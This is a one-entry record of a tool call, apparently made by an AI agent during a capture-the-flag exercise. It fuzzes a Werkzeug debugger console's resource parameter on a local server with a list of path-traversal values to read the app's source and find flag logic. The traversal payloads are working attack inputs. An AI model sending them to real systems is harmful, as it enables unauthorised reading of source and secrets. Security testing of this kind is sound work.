# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 Werkzeug 调试器 resource 接口是否存在路径穿越，以读取 /app 源码定位 flag 逻辑","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":1500,"max-requests":8,"timeout":10,"url":"http://127.0.0.1:5003/console?__debugger__=yes\u0026cmd=resource\u0026f={{params(f)}}","variables":{"f":["../app.py","../../app.py","..%2fapp.py","..%2f..%2fapp.py","/app/app.py","../../../app/app.py","..%2f..%2f..%2fapp%2fapp.py","../../app/schema.py"]}},"identifier":"debugger_resource_traversal"}
```

